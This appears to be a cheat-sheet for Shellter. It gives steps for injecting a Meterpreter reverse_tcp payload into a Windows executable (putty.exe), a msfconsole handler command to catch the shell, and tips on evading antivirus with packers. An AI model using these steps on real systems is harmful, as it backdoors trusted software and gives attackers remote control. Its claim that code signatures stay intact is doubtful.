# Introduction

+ Shellter is a dynamic Windows PE shellcode injection tool, designed to inject code without breaking the target binary.
+ Unlike dumb code-cave tools, it tracks actual execution flow and injects at a location that will be reached.
+ Trains the binary so the host executes normally, defeating static signature scanning and break-point AV.
+ Dual-mode design: Auto handles everything for you, Manual gives full control of the injection point.

# Commands

1. **Launch Shellter (interactive wizard):**
```bash
$ sudo shellter
```

2. **Pick operation mode, Auto for beginners or Manual for fine control:**
```
Operation Mode : Auto/Manual
```

3. **Set the target PE and toggles:**
```
PE Target : /root/putty.exe
Enable Stealth : Y/N
Use Certificate : Y/N
```

4. **Choose the payload — a built-in Meterpreter finisher or custom raw shellcode:**
```
Payload : Use a custom payload? Y/N
Select a payload by number e.g. reverse_tcp
```

5. **Set connection parameters for the reverse payload:**
```
LHOST : 192.168.1.10
LPORT : 4444
```
+ Start a handler first: `msfconsole -x 'use multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.1.10; run'`.

6. **Run the patched binary and catch your session:**
```bash
$ wine ./putty.exe
```

## Options

+ Stealth mode keeps the original binary's icon, metadata, and code signature intact.
+ Default payload type is `Meterpreter_Reverse_TCP`; custom payloads accept raw shellcode blobs.

## Notes

+ Authorization: injecting shellcode into executables is offensive — only on authorized binaries.
+ Kali install: `apt install shellter` (32-bit package; may need `dpkg --add-architecture i386`).
+ Arch: `yay -S shellter` from the AUR, or run the Windows exe through Wine.
+ Injected EXEs are detected by many AVs — pair with polymorphic output or packers for real engagements.
